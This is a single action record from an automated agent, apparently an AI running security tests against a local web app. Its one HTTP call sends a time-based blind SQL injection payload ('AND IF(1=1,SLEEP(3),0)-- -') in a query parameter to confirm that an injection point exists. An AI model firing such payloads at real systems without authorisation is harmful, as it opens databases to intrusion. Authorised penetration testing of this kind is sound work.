# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证时间盲注真条件以确认注入点可靠

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~6s, 若延迟\u003e3s则确认SLEEP在真条件下触发","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"category=Nature' AND IF(1=1,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"验证时间盲注真条件以确认注入点可靠","identifier":"sqli_time_blind_verify_true","next_movements":[]}
```

